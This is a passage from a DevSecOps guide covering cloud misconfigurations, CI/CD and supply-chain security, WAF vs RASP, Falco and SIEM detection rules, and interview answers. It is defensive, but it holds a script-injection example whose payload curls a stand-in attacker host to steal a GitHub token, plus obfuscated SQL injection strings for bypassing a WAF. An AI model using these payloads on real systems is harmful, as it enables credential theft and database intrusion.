    }]
  })
}
# This is effectively root access to your entire AWS account

# FIXED: least privilege
resource "aws_iam_policy" "payment_service" {
  policy = jsonencode({
    Statement = [
      {
        Effect = "Allow"
        Action = [
          "secretsmanager:GetSecretValue"  # Only what it needs
        ]
        Resource = [
          "arn:aws:secretsmanager:us-east-1:123:secret:prod/payment/*"  # Specific path
        ]
      }
    ]
  })
}

# 4. Unencrypted RDS database
resource "aws_db_instance" "database" {
  engine         = "postgres"
  instance_class = "db.t3.medium"
  storage_encrypted = false     # WRONG: plaintext at rest
  # If AWS EBS volume is ever accessed, data readable
}

# FIXED:
resource "aws_db_instance" "database" {
  engine            = "postgres"
  storage_encrypted = true      # Encrypt with KMS
  kms_key_id        = aws_kms_key.rds_key.arn
}

# 5. Secrets hardcoded in Terraform
resource "aws_db_instance" "database" {
  password = "MySuperSecretPass!"  # EXPOSED in state file AND git history!
}

# FIXED: Use data source from secrets manager
data "aws_secretsmanager_secret_version" "db_password" {
  secret_id = "prod/database/master-password"
}

resource "aws_db_instance" "database" {
  password = data.aws_secretsmanager_secret_version.db_password.secret_string
}
# Still goes into state file - consider using manage_master_user_password = true
```

### GitOps Security

GitOps uses Git as the single source of truth for infrastructure. Changes go through Pull Requests, giving you audit trail, approval process, and automated testing before anything changes in production.

Security considerations:
- Git repository access = infrastructure change capability. Protect repo with MFA, branch protection.
- ArgoCD / Flux sync secrets: the CD system needs credentials to apply changes. Protect these.
- Drift detection: if someone changes AWS console directly (not via Terraform), you need to detect and alert on this.

```bash
# Detect drift: Terraform plan on CI schedule
# If plan shows unexpected changes: alert (someone changed outside IaC)
terraform plan -detailed-exitcode
# Exit code 0: no changes
# Exit code 1: error
# Exit code 2: changes detected (potential drift)
```

---

## 5. CI/CD Pipeline Security

### SolarWinds 2020 — The Attack That Changed Everything

On December 8, 2020, FireEye (a major cybersecurity firm) disclosed that their offensive security tools had been stolen. Investigation revealed the source: attackers (later attributed to APT29/Cozy Bear, Russian SVR intelligence) had compromised SolarWinds' build infrastructure months earlier.

The attack chain:
1. Attackers (unknown entry point) gained access to SolarWinds' internal development environment
2. They modified a single build script (`SolarWinds.Orion.Core.BusinessLayer.dll`)
3. The modification checked for specific conditions (not in test environment, not in sandbox) before activating
4. During the build process, SUNBURST backdoor was inserted into the Orion software binary
5. SolarWinds signed the malicious binary with their legitimate code signing certificate
6. The signed binary was distributed via SolarWinds' normal software update mechanism
7. 18,000+ organizations installed the update
8. Backdoor activated, called home to attacker C2 servers
9. Attackers had stealthy remote access to networks of US government, Microsoft, Intel, Cisco, and hundreds more

**Why signature verification didn't help**: The malicious code was signed by SolarWinds' legitimate certificate. Customers couldn't distinguish it from a legitimate update. The attack defeated supply chain trust at the signing level.

**What WOULD have helped**:
- Integrity verification of build scripts (detect modification of build pipeline)
- Reproducible builds (build same source → same binary, detectable if it doesn't)
- SBOM + provenance (build metadata showing what source produced this binary)
- Build system anomaly detection (unusual network connections from build servers)
- SLSA (Supply-chain Levels for Software Artifacts) framework

```
CI/CD Pipeline Attack Surface:
================================

[Developer] --[git push]--> [SCM: GitHub/GitLab]
                                      |
                             [Webhook trigger CI]
                                      |
                            [CI Runner: GitHub Actions]
                            
                            This runner has access to:
                            - Source code
                            - Secrets (cloud creds, signing keys)
                            - Container registry (push images)
                            - Kubernetes cluster (deploy)
                            - All other pipeline secrets
                                      |
                           [Build: compile, test, scan]
                                      |
                           [Artifact: container image]
                                      |
                           [Registry: ECR/Docker Hub]
                                      |
                           [CD: ArgoCD pulls image]
                                      |
                           [Production Kubernetes]

Attack vectors:
===============
[SCM]      -> Compromise repo, inject malicious code
[Runner]   -> Compromise runner environment, steal ALL secrets, modify build
[Secrets]  -> Long-lived credentials in env vars, stolen from runner
[Build]    -> Inject malicious dependency (supply chain)
[Artifact] -> Tamper with image post-build, before push
[Registry] -> Push malicious image with same tag
[CD]       -> Compromise ArgoCD credentials -> deploy anything
```

### GitHub Actions Security — Complete Hardening Guide

```yaml
name: Secure Production Pipeline

on:
  push:
    branches: [main]

# CRITICAL: minimal permissions (default is too permissive)
permissions:
  contents: read      # Read source code
  id-token: write     # OIDC authentication (for cloud, no stored secrets)
  # NOT: permissions: write-all (gives everything)

jobs:
  build-and-deploy:
    runs-on: ubuntu-latest
    
    steps:
      # Pin to SHA, not tag!
      # @v4 can be changed by the action maintainer to point to different code
      # @sha means this EXACT commit, immutable
      - uses: actions/checkout@b4ffde65f46336ab88eb53be808477a3936bae11  # v4.1.1
      
      # OIDC: No long-lived credentials!
      # Instead of: AWS_ACCESS_KEY_ID + AWS_SECRET_ACCESS_KEY stored as secrets
      # GitHub Actions requests a short-lived JWT from GitHub OIDC
      # AWS validates JWT, issues temporary credentials
      # Credentials expire after ~1 hour, never stored anywhere
      - name: Configure AWS via OIDC
        uses: aws-actions/configure-aws-credentials@e3dd6a429d7300a6a4c196c26e071d42e0343502  # v4.0.2
        with:
          role-to-assume: arn:aws:iam::123456789012:role/GitHubActions-Deploy-Role
          aws-region: us-east-1
          # AWS Role trust policy must allow github.com OIDC provider
          # and restrict to specific repo + branch
      
      - name: Secret scanning
        run: |
          curl -sSfL https://raw.githubusercontent.com/trufflesecurity/trufflehog/main/scripts/install.sh | sh
          trufflehog git file://. --only-verified --since-commit ${{ github.event.before }}
      
      - name: SAST
        uses: returntocorp/semgrep-action@fcd5ab7459e8d91cb1777481980d1b18b4fc6cf e  # pin SHA
        with:
          config: p/owasp-top-ten
        
      - name: Build Docker image with provenance
        run: |
          docker build -t myapp:${{ github.sha }} .
          
      - name: Container vulnerability scan
        run: |
          trivy image --exit-code 1 --severity CRITICAL,HIGH \
            --ignore-unfixed myapp:${{ github.sha }}
          
      - name: Generate SBOM
        run: |
          syft myapp:${{ github.sha }} -o cyclonedx-json > sbom.json
          
      # Sign the container image with Sigstore/cosign
      # Creates tamper-evident record of who built this, from what source
      - name: Sign image with Sigstore
        run: |
          cosign sign --yes \
            --rekor-url=https://rekor.sigstore.dev \
            myapp:${{ github.sha }}
            
      - name: Push to ECR
        run: |
          docker push myapp:${{ github.sha }}
          # NEVER push :latest - always use specific SHA
```

**GitHub Actions security checklist:**

```bash
# Actions security audit:

# 1. Check all actions are pinned to SHA, not tag
grep -r "uses:" .github/workflows/ | grep -v "@[a-f0-9]\{40\}"
# Any action using @v1, @main, etc. should be pinned to SHA

# 2. Check for unnecessary permissions
grep -A10 "permissions:" .github/workflows/*.yml

# 3. Check for long-lived credentials stored as secrets
# In GitHub UI: Settings > Secrets and variables > Actions
# Look for: AWS_ACCESS_KEY_ID, AWS_SECRET_ACCESS_KEY
# These should be replaced with OIDC

# 4. Check for dangerous: ${{ github.event.* }} in run steps
# Without context filtering, user-controlled input can inject commands
grep -r 'run.*github\.event\.' .github/workflows/
# This is "Script Injection" vulnerability in GitHub Actions

# Example of dangerous pattern:
# - run: echo "PR title: ${{ github.event.pull_request.title }}"
# Attack: PR title = "; curl attacker.com/steal?token=$GITHUB_TOKEN"
# FIXED: use env variable
# - run: echo "PR title: $PR_TITLE"
#   env:
#     PR_TITLE: ${{ github.event.pull_request.title }}  # Safely assigned
```

### SLSA (Supply-chain Levels for Software Artifacts)

SLSA (pronounced "salsa") is a security framework developed by Google, now hosted at OpenSSF. It defines levels of assurance for software supply chain integrity.

```
SLSA Levels:
=============

Level 0: No guarantees
  - No provenance, no verification
  - "I downloaded this binary from the internet"

Level 1: Provenance Generated
  - Build produces signed provenance document
  - "This binary was built from commit abc123 on 2024-01-15"
  - Can be self-signed (not highly trustworthy, but a start)

Level 2: Hosted Build Service
  - Built on a hosted build platform (GitHub Actions, Cloud Build)
  - Provenance signed by the build platform
  - "GitHub Actions confirms this binary was built from commit abc123"

Level 3: Hardened Build
  - Build platform is hardened (ephemeral environments, no persistent state)
  - Provenance is non-falsifiable
  - Build is isolated (can't affect other builds, can't be affected)

Level 4: Two-Party Review + Hermetic Builds
  - Every change requires two-person review
  - Hermetic builds: build output depends ONLY on inputs (no network, no env)
  - Full bit-for-bit reproducibility
  - Highest assurance: "This binary is exactly what you'd get building from source"
```

**Target for most organizations:** SLSA Level 2 (using GitHub Actions with provenance) is achievable today. SLSA Level 3 requires more infrastructure investment. SLSA Level 4 is for critical infrastructure (think: the Kubernetes binary itself).

```bash
# Generate SLSA provenance with slsa-github-generator:
- uses: slsa-framework/slsa-github-generator/.github/workflows/generator_container_slsa3.yml@v1.9.0
  with:
    image: myapp
    digest: ${{ steps.build.outputs.digest }}
    
# Verify provenance before deployment:
cosign verify-attestation \
  --type slsaprovenance \
  --certificate-identity-regexp "^https://github.com/myorg/myrepo" \
  --certificate-oidc-issuer https://token.actions.githubusercontent.com \
  myapp:${{ github.sha }}
```

---

## 6. Cloud Security Posture Management (CSPM)

### What CSPM Does

Cloud Security Posture Management continuously audits cloud configuration against security best practices and compliance standards. It answers: "Are all our cloud resources configured securely, right now?"

Cloud misconfigurations are the leading cause of cloud security breaches. Not sophisticated attacks — simple misconfiguration. An S3 bucket with public access. A security group with 0.0.0.0/0 on port 22. An RDS database with a public endpoint.

### Top Cloud Misconfigurations (Real Breach Causes)

**1. S3 Bucket Public Access**

Public S3 buckets have exposed: customer PII, database backups, source code, private keys, application configs. The list of companies affected is enormous.

```bash
# Check for public S3 buckets (Prowler):
prowler -c s3_bucket_public_access_block_enabled

# Fix via AWS CLI:
aws s3api put-public-access-block \
  --bucket BUCKET-NAME \
  --public-access-block-configuration \
    BlockPublicAcls=true,IgnorePublicAcls=true,BlockPublicPolicy=true,RestrictPublicBuckets=true
```

**2. Security Groups Open to 0.0.0.0/0**

SSH (22), RDP (3389), database ports (5432, 3306, 1433, 27017) open to the entire internet.

Reality: Shodan.io (a search engine for internet-connected devices) shows hundreds of thousands of exposed databases at any given time. SSH brute force bots begin hammering new EC2 instances within minutes of creation.

```bash
# Find security groups with 0.0.0.0/0 on dangerous ports:
aws ec2 describe-security-groups --query \
  "SecurityGroups[?contains(IpPermissions[].IpRanges[].CidrIp, '0.0.0.0/0') && \
   contains(IpPermissions[].ToPort, \`22\`)].GroupId"
```

**3. Root Account Without MFA**

The AWS root account bypasses IAM policies — it has unrestricted access to everything, including the ability to close the entire account. If compromised without MFA: attacker can delete all resources, modify all permissions, exfiltrate everything.

```bash
# Check root account MFA (Prowler):
prowler -c iam_root_mfa_enabled

# AWS Config rule:
aws configservice put-config-rule --config-rule '{
  "ConfigRuleName": "root-mfa-enabled",
  "Source": {"Owner": "AWS", "SourceIdentifier": "ROOT_MFA_ENABLED"}
}'
```

**4. IAM Wildcard Permissions**
```json
{
  "Effect": "Allow",
  "Action": "*",      // Every API call
  "Resource": "*"     // On everything
}
```
If an IAM user, role, or service account with this policy is compromised: complete AWS environment takeover. Delete all resources. Exfiltrate all data. Create new admin users for persistence.

**5. CloudTrail Disabled**

CloudTrail logs all AWS API calls. It's the forensic record for incident investigation. Without it: if compromised, you have NO evidence of what attackers did — which resources they accessed, what data they exfiltrated, what persistence mechanisms they established.

Attackers actively try to disable CloudTrail as a first step after gaining access. Solution: Alert on CloudTrail deletion/disable events, require MFA for CloudTrail modifications, replicate logs to a separate account attackers can't reach.

### CSPM Tools

```bash
# Prowler: AWS-focused, 300+ checks, maps to CIS, NIST, GDPR, PCI-DSS
# Cross-platform: runs on Linux/macOS with Python

# Full audit:
prowler aws

# Specific compliance framework:
prowler aws --compliance cis_1.4_aws

# Specific check categories:
prowler aws --category infrastructure, iam

# Output formats:
prowler aws -M json-asff  # AWS Security Hub format
prowler aws -M csv        # Spreadsheet
prowler aws -M html       # HTML report

# ScoutSuite: multi-cloud (AWS, GCP, Azure, Alibaba)
# Generates HTML report with findings by category:
scout aws --report-dir ./scout-report

# For GCP:
scout gcp --user-account

# For Azure:
scout azure --cli

# Steampipe: SQL-based cloud querying
steampipe query "SELECT * FROM aws_s3_bucket WHERE bucket_policy_is_public = true"
```

---

## 7. Runtime Security & RASP

### WAF vs RASP — Understanding the Difference

Both WAF and RASP protect web applications, but at different layers and with different trade-offs.

**WAF (Web Application Firewall):**
Position: OUTSIDE the application, at the network edge (reverse proxy)
How it works: Inspects HTTP request/response content, applies rules to detect attack patterns
Example rules: "Block any request containing `UNION SELECT`"

```
Without WAF:
Attacker --[malicious HTTP]--> App --[SQLi executes]--> Database
                                                              ^
                                                          Breach

With WAF:
Attacker --[malicious HTTP]--> WAF --[BLOCKED!]
                                         |
                               (doesn't reach app)
```

WAF advantages:
- No application modification needed
- Protects all services behind it
- Fast to deploy (hours, not sprint)
- Good against known attack patterns (OWASP ModSecurity Core Rule Set)

WAF limitations:
- Pattern-based: can be bypassed with obfuscation
- No application context: doesn't know if `SELECT` is in a code comment or SQL
- False positives on legitimate requests containing "SQL-like" content
- Cannot detect business logic attacks

WAF bypass example:
```
Standard SQLi (blocked by WAF):
  username=admin'--

WAF bypass (obfuscated):
  username=admin'%0a-- (newline injection)
  username=admin'/*!50000-- */ (MySQL version comment)
  username=ADMIN'-- (case variation)
  username=admin%27-- (URL encoding)
```

**RASP (Runtime Application Self-Protection):**
Position: INSIDE the application (agent instrumented at runtime, hooks into app framework)
How it works: Intercepts internal function calls at the application layer — knows when user input is about to be used in a SQL query
Example: "User input reached `db.execute()` without parameterization → BLOCK"

```
RASP intercepts at the application layer:
========================================

HTTP Request
     |
[WAF: pattern check]
     |
[Application Code]
     |
[RASP agent hooks here]
     |
[Framework: SQLAlchemy, JDBC, etc.]
     |
[RASP checks: is this query built from tainted user input?]
     |
[Database]

RASP knows:
- Exact SQL query being executed
- Which parts came from user input
- Whether it's parameterized
- Can BLOCK the actual attack, not just the HTTP pattern
```

RASP advantages:
- Context-aware: knows exactly what the application is doing
- Much harder to bypass (attacker must bypass RASP even if WAF is defeated)
- Detects unknown attack patterns (not signature-based)
- Lower false positive rate (understands application logic)

RASP limitations:
- Requires instrumentation of each application (can't protect all services from one place)
- Language-specific (different RASP for Java, Python, Node.js)
- Performance overhead (intercepting function calls adds latency)
- Complex to deploy and maintain

**When to use which:**
- WAF: perimeter defense, broad coverage, fast deployment
- RASP: high-value applications where WAF bypass risk is unacceptable
- Together: WAF at edge for volume filtering + RASP in app for precision blocking

```
WAF + RASP Defense in Depth:
==============================

Attacker
   |
[WAF] -- Blocks 90% of attacks using known patterns
   |
[App + RASP] -- Blocks 95%+ of remaining with context-aware detection
   |
[Database] -- Even if both bypassed: parameterized queries prevent SQLi
```

### Falco for Production Security Monitoring

Deploy Falco and configure custom rules for your specific applications:

```bash
# Install Falco via Helm on Kubernetes:
helm repo add falcosecurity https://falcosecurity.github.io/charts
helm install falco falcosecurity/falco \
  --namespace falco-system --create-namespace \
  --set driver.kind=ebpf \
  --set falcosidekick.enabled=true \
  --set falcosidekick.config.slack.webhookurl="YOUR_WEBHOOK"

# Custom rules for your application:
cat > /etc/falco/custom-rules.yaml << 'EOF'
# Alert: unexpected outbound connection from your API container
- rule: Unexpected outbound connection from api-service
  desc: api-service made an unexpected outbound connection
  condition: >
    outbound and
    container.name = "api-service" and
    not fd.sip.name endswith ".internal" and
    not fd.l4proto = udp and
    not fd.sport in (443, 80)
  output: >
    Unexpected outbound from api-service
    (dest=%fd.rip:%fd.rport container=%container.name
    user=%user.name cmd=%proc.cmdline)
  priority: HIGH

# Alert: kubectl exec into production pod (suspicious in prod)
- rule: Terminal shell in production pod
  desc: Someone exec'd a shell into a production pod
  condition: >
    spawned_process and
    proc.name in (bash, sh, zsh, dash, fish, ash) and
    container.name startswith "prod-"
  output: >
    Shell spawned in production pod
    (pod=%k8s.pod.name ns=%k8s.ns.name shell=%proc.name
    user=%user.name cmdline=%proc.cmdline)
  priority: WARNING
EOF

# View Falco alerts:
kubectl logs -l app.kubernetes.io/name=falco -n falco-system -f
```

### Security Monitoring and Structured Logging

What to log (in JSON format for SIEM ingestion):
```json
{
  "timestamp": "2024-01-15T10:30:00.000Z",
  "event_type": "authentication_failure",
  "severity": "medium",
  "user_id": null,
  "username": "admin@company.com",
  "ip_address": "185.220.101.47",
  "user_agent": "python-requests/2.28.0",
  "endpoint": "/api/v1/auth/login",
  "reason": "invalid_credentials",
  "attempt_number": 5,
  "request_id": "req-abc-123",
  "session_id": null,
  "geo_location": {
    "country": "RU",
    "city": "Moscow"
  }
}
```

What to NEVER log:
- Passwords (even wrong ones — they might be typos of correct passwords)
- Credit card numbers, CVV codes
- Social Security Numbers, National ID numbers
- Access tokens, API keys, JWT tokens
- Encryption keys
- Full session identifiers (hash them if needed for correlation)

**SIEM Correlation Rules for Attack Detection:**

```
Rule 1: Credential Stuffing Detection
  IF: same IP has > 10 auth failures in 60 seconds
  ACROSS: any usernames (different usernames = stuffing, not brute force)
  THEN: alert HIGH, block IP for 1 hour

Rule 2: Password Spraying Detection
  IF: > 50 accounts each have exactly 1 auth failure in 60 minutes
  FROM: same IP or same /24 subnet
  THEN: alert CRITICAL (spraying to avoid lockout)

Rule 3: Successful Login After Multiple Failures
  IF: auth_failure count > 5 followed by auth_success
  FROM: same IP within 30 minutes
  THEN: alert HIGH (may indicate successful brute force)

Rule 4: Impossible Travel
  IF: auth_success for user_id=X from country=US
  FOLLOWED BY: auth_success for user_id=X from country=CN
  WITHIN: 1 hour
  THEN: alert CRITICAL, require re-authentication with MFA

Rule 5: Bulk Data Access Post-Auth
  IF: auth_success event for user_id=X
  FOLLOWED BY: > 1000 records returned in next 10 minutes
  FOR: user who typically retrieves < 50 records/day
  THEN: alert HIGH (potential data exfiltration)
```

---

## 8. Security Metrics & Reporting

### Vulnerability SLA Framework

Having defined SLAs for vulnerability remediation creates clear accountability and ensures critical issues get addressed before attackers exploit them.

```
VULNERABILITY SLA TABLE:
==========================

Severity    CVSS Score    SLA Target    Example Vulnerabilities
Critical    9.0 - 10.0    24 hours      Log4Shell, Spring4Shell, active exploit
                                        Remote code execution, no auth required
                                        
High        7.0 - 8.9     7 days        RCE requiring auth, SQLi, XXE injection
                                        Authentication bypass, SSRF
                                        
Medium      4.0 - 6.9     30 days       XSS requiring user interaction,
                                        information disclosure, CSRF
                                        
Low         0.1 - 3.9     90 days       Minor information disclosure,
                                        low-impact misconfigurations

Considerations beyond CVSS:
- CISA KEV (Known Exploited Vulnerabilities): regardless of CVSS, if in KEV
  treat as Critical and patch within 24 hours
- Internet-facing vs internal: same CVSS, different urgency
- Data sensitivity: vulnerability affecting payment data vs internal wiki
- Compensating controls: WAF rule mitigating the risk temporarily
```

**Tracking SLA compliance:**
- Daily report: vulnerabilities approaching SLA deadline
- Weekly report: SLA breach count by team, trend over 12 weeks
- Monthly report: overall security debt trend (total open vulnerabilities × severity weight)
- Escalation: if Critical SLA is missed, auto-page the team lead AND security team

### Red Team / Blue Team / Purple Team

**Red Team**: Offensive security team that simulates real attackers. Objectives, methods, and timeline kept secret from Blue Team to test realistic detection/response. Time-boxed engagements (2-4 weeks). Output: attack narratives with evidence, MITRE ATT&CK mapping.

**Blue Team**: Defensive security team (SOC analysts, incident responders, detection engineers). Uses SIEM, EDR, network monitoring. Responds to Red Team activities (though without knowing it's a test). Output: detection rate, MTTD, MTTR metrics.

**Purple Team**: Red and Blue working together, in real-time. Red attacks, Blue tries to detect. If Blue misses, Red explains what they did and why it wasn't detected. Blue updates detection rules. Red tries to evade new detection. Continuous improvement loop. More efficient than separate Red/Blue engagements.

### Executive Reporting — Business Language

Security reports for engineers use technical metrics. Reports for executives must speak business language.

**Technical report (engineer audience):**
"We found 3 SQLi vulnerabilities in the search API (CWE-89), CVSS 8.1. Two have public PoC exploits. One requires authentication to exploit."

**Executive report (business audience):**
"We identified three vulnerabilities in our search system that could allow unauthorized access to customer data. If exploited by an attacker with basic technical skills, they could potentially extract all 2.3 million customer records. Under GDPR, a breach of this scale could result in fines up to €20M or 4% of annual revenue (€12M for our company). Additionally, customer notification requirements could impact trust and result in estimated 8% churn based on industry benchmarks. Remediation cost: 3 days of engineering work plus testing. Risk-adjusted expected value of remediation: €960,000 (based on 10% annual breach probability). Recommended action: prioritize in next sprint. Timeline: 2 weeks."

**Executive dashboard metrics:**
- Mean Time to Detect (trend: going down is good)
- Mean Time to Respond (trend: going down is good)  
- % of critical vulnerabilities patched within SLA (trend: going up is good)
- Security debt total (trend: going down is good)
- % of services with security scanning coverage (target: 100%)
- Number of security champions trained (organizational health metric)

---

## Expert Discussion: Alex & Jordan

*Alex is a DevOps engineer who has built CI/CD pipelines for 5 years and is skeptical of security overhead. Jordan is a DevSecOps architect who has investigated three production breaches and has the scars to prove it.*

---

**Alex:** Jordan, let me just say it — DevSecOps, in practice, often means "DevOps but slower." Every security gate I've implemented has eventually become a source of developer friction. Our container scan added 12 minutes to every pipeline. Developers started skipping staging and deploying directly to cut time. Did we make things more or less secure?

**Jordan:** You've identified a real failure mode — and the answer is: you made things less secure, but not because of security scanning. You made them less secure because the security was implemented in a way that created incentives to bypass it. The 12-minute scan is a tooling problem, not a DevSecOps problem. Trivy with a cached CVE database and scanning only for HIGH/CRITICAL should take under 3 minutes. If it's taking 12, something is misconfigured. When developers bypass staging, that's a signal that the pipeline needs engineering work, not that security scanning is wrong.

**Alex:** Fair point on tuning. Let me ask a harder question: is Kubernetes secure out of the box? I've read that RBAC is the answer, but most teams I've worked with have everything running as `default` service account with no network policies. If the answer is "configure it properly," that's a lot of configuration for teams that just want to ship features.

**Jordan:** No. Kubernetes is absolutely NOT secure out of the box. The defaults are optimized for ease of use, not security. Default service account is auto-mounted in every pod and often has more permissions than it should. No default network policies means every pod can reach every other pod. etcd secrets aren't encrypted at rest by default — they're base64-encoded, which is trivially decodable. API server may have anonymous access still enabled in some configurations. The honest answer is: Kubernetes security requires intentional configuration, and most teams dramatically underinvest in it. The good news is that baseline hardening — disable default SA auto-mount, add default-deny NetworkPolicies, encrypt secrets at rest, enable PodSecurity admission with "restricted" profile — can be done in a few days and eliminates the most common attack paths. It's a one-time investment that pays dividends for years.

**Alex:** What about supply chain security after SolarWinds? SolarWinds had code signing, they had a build process, they were a legitimate software company. If even that got compromised, what can we actually do?

**Jordan:** SolarWinds showed that supply chain trust must be built differently. The answer isn't "sign the binary" — that just proves the binary is authentic, not that it was built from clean source code. The answer is provenance: cryptographic proof of WHERE and HOW a binary was built, linking it back to a specific source commit, on a specific CI system, at a specific time. SLSA Level 2 (available today with GitHub Actions + Sigstore) gives you that. When you verify a container image's SLSA provenance before deploying it, you're verifying: "GitHub Actions built this from commit abc123 in repo myorg/myapp, and the cryptographic signature proves no one tampered with it afterwards." If SolarWinds had SLSA provenance generation in their build pipeline, the modification of the build script would have produced a build output that didn't match the expected provenance, detectable before distribution.

**Alex:** RASP vs WAF — I've seen vendors aggressively marketing RASP as the future. Is it actually better, or is this just vendor marketing?

**Jordan:** It's not marketing — RASP is genuinely better for specific use cases. WAF is better for broad coverage and speed of deployment. The real answer is "both." WAF at the perimeter handles high-volume attacks using known patterns — it's excellent at blocking the 90% of attacks that are automated scans using well-known payloads. RASP handles the sophisticated 10% that bypass WAF through obfuscation, encoding tricks, or novel patterns. RASP catches these because it doesn't care what the HTTP request looks like — it only cares whether user input is reaching a dangerous function call without sanitization. For a small company: WAF is sufficient to start. For a company with customer data that attracts sophisticated attackers: WAF + RASP is the right architecture.

**Alex:** Let's talk about the CI/CD pipeline security specifically. Hard-fail vs soft-fail. I've been on both extremes — hard-fail on everything led to suppression. Soft-fail on everything led to nobody caring. What's the right balance?

**Jordan:** The right balance is: hard-fail for things that represent immediate catastrophic risk, soft-fail with accountability for everything else. My framework: Secrets detected → always hard-fail, no exceptions. A secret in code is a breach in progress. New CRITICAL CVE introduced in this PR (not legacy) → hard-fail. CISA Known Exploited Vulnerability in your dependency → hard-fail. High CVSS in this PR → soft-fail + auto-create JIRA ticket assigned to the PR author, with SLA. Legacy issues → track in security dashboard with SLA, don't fail PRs. The key insight: soft-fail only works if there's accountability. If soft-fail just logs to a dashboard nobody looks at, it's theater. If soft-fail auto-creates a ticket, assigns it, and tracks SLA compliance with management visibility — that's real accountability without blocking velocity.

**Alex:** Is Falco actually useful, or is it just another alert-fatigue source? I've deployed it twice and both times it generated so much noise from normal operations that people disabled it.

**Jordan:** Falco out-of-the-box is an alert-fatigue source. The default rules are conservative and comprehensive — they'll alert on things that are suspicious in theory but normal in your specific environment. The key: tune Falco for YOUR environment before enabling alerting. The process: run Falco in log-only mode for 2 weeks. Review EVERYTHING it flags. For each alert category: is this normal for our environment? If yes, add it to the exception list. After 2 weeks, you have a Falco rule set with accurate exceptions for your specific applications and workflows. THEN enable alerting. Done correctly, Falco alerts become high-signal — when you get a Falco alert, it's worth investigating. The most valuable Falco rules for most environments: shell spawned in production container (never normal), unexpected outbound network connection, sensitive file read by unexpected process, and privilege escalation attempt.

**Alex:** On the cultural side: how do you convince an engineering team that security is their responsibility, not the security team's responsibility? I've seen "that's a security problem, security team will fix it" so many times.

**Jordan:** The mindset shift happens when the consequences are visible and personal. Abstract "security is everyone's responsibility" slogans don't work. What works: after a security incident (even a minor one), do a blameless postmortem with the development team — not the security team alone. When developers understand exactly what happened, what data was exposed, what the business impact was, and how a developer-accessible check would have prevented it, the mindset shifts. Second: make security wins visible. When a Security Champion in the team catches a vulnerability in code review, announce it at the team meeting: "Alex found and prevented a potential SSRF vulnerability that could have allowed attackers to access our cloud metadata service. This prevented a potential credential theft." When developers feel pride in security wins, they seek more of them.

**Alex:** What's your biggest prediction for DevSecOps in the next 3 years?

**Jordan:** AI-assisted security. Not AI replacing security engineers, but AI dramatically accelerating both offensive and defensive capabilities. On offense: AI generating novel attack patterns that bypass pattern-based WAFs and SAST rules. On defense: AI-based anomaly detection that learns what "normal" looks like for your specific application and alerts on deviations that rule-based systems miss. We're already seeing this with GitHub Copilot suggesting insecure code (it's been trained on publicly available code, including insecure code), and with AI-powered DAST that can understand application context better than template-based tools. The organizations that will fare best are those that have DevSecOps fundamentals in place — because AI tools augment good practices, they don't replace absent ones. You can't AI your way out of no SBOM, no pipeline security, no runtime monitoring.

**Alex:** One last thing: what do you tell a 5-person startup that says they don't have time for all this?

**Jordan:** I tell them: you don't have time for a breach either, and you definitely don't have the budget. At 5 people, you do three things: First, enable GitHub Secret Scanning (free, enabled by default on public repos, enable it on private repos for free in GitHub). This catches the most common breach vector — accidentally committed credentials. Second, run `npm audit` or `pip-audit` or `gradle dependencyCheckAnalyze` in your CI/CD. This is one command that tells you if you're running vulnerable dependencies. Free, takes 30 seconds to set up. Third, use a managed cloud provider (Vercel, Railway, Fly.io, Heroku) rather than managing your own Kubernetes. They handle patching, network security, runtime isolation. You get reasonable security defaults without hiring a DevSecOps engineer. These three things, which take less than a day to set up, address the three most common causes of startup breaches: credential theft, vulnerable dependencies, and infrastructure misconfiguration.

---

## Top 10 DevSecOps Interview Questions

### 1. Explain how the SolarWinds supply chain attack worked and what defenses would have prevented or detected it.

SolarWinds was a software company providing IT monitoring software (Orion) to 300,000+ organizations including major US government agencies. Between March-June 2020, attackers (APT29, attributed to Russian SVR) compromised SolarWinds' build infrastructure. They modified a build script that ran during the compilation of Orion software, injecting malicious code (SUNBURST backdoor) into the resulting binary. The malicious binary was signed with SolarWinds' legitimate code signing certificate and distributed to 18,000+ customers as a routine software update. The backdoor lay dormant for up to 2 weeks, then contacted attacker C2 servers. The attack affected the US Treasury, State Department, parts of DoD, Microsoft, Intel, Cisco, FireEye, and hundreds more. It went undetected for 9+ months.

**Why traditional defenses failed:**
Code signing: the binary was signed by SolarWinds' legitimate certificate — signing proves authenticity of the signer, not integrity of the content. Antivirus: SUNBURST was designed to evade AV detection, using legitimate SolarWinds DLL infrastructure and masquerading as normal Orion behavior. Network monitoring: C2 traffic was disguised as legitimate Orion telemetry using domain generation algorithms that blended with normal DNS patterns.

**What would have helped:**

SLSA Framework (Supply-chain Levels for Software Artifacts): requires cryptographic provenance — a signed attestation of exactly what source code was compiled, on what build system, at what time. If the build script was modified, the provenance wouldn't match — detectable before distribution.

Reproducible Builds: building the same source code should produce the same binary bit-for-bit. If attackers modify build scripts, the resulting binary differs from what a clean build would produce. A reproducible build verification step in the release process would have detected the difference.

Build system integrity monitoring: behavioral monitoring on the build servers (Falco-equivalent for build systems) would have detected unexpected code injection, unusual file modifications, and anomalous network connections from build machines.

Binary analysis post-build: automated analysis of the compiled binary comparing it to the previous release would have detected the addition of new code (SUNBURST DLL).

Separation of build and signing environments: if the build system and code signing system are separate (signing requires human approval + HSM), an attacker who compromised the build system can't automatically get a signed binary.

Supply chain audit programs: SSDF (Secure Software Development Framework), NIST 800-218, and now EO 14028 requirements mandate build system integrity controls.

Detection that eventually worked: FireEye noticed unusual lateral movement in their own network tracing back to SolarWinds Orion. The sophisticated detection was serendipitous — it was found by a victim noticing anomalous behavior, not by the supply chain controls that should have prevented it.

---

### 2. A developer is using --privileged flag in production Docker containers "because it was easier." How do you address this?

The `--privileged` flag disables ALL container security controls. A privileged container has access to all host devices, can load kernel modules, mount any filesystem, and bypass all namespace isolation. An attacker who achieves RCE in a privileged container can escape to the host in seconds by mounting the host filesystem and chrooting, or by loading a malicious kernel module, or by accessing the Docker socket. This is not a theoretical risk — it's a well-documented, trivially executable escape.

**Immediate technical response:**

First, understand the actual requirement. The developer said "it was easier" — what did they actually need? Common legitimate reasons people reach for --privileged:
- Bind to a port below 1024 (just need `--cap-add NET_BIND_SERVICE` or run on port 8080)
- Access `/dev/fuse` for FUSE filesystems (`--device=/dev/fuse` and `--cap-add SYS_ADMIN` — still risky)
- Docker-in-Docker for CI builds (use kaniko, buildah, or Podman rootless instead)
- Mount NFS/CIFS filesystems (mount on host, mount bind into container instead)
- Debug a container issue (use ephemeral debug containers with `kubectl debug`, not privileged production containers)

For 95% of use cases, `--privileged` is not the correct solution. The correct solution is adding the specific capability needed with `--cap-add`.

**Prevention — make privileged impossible to deploy:**

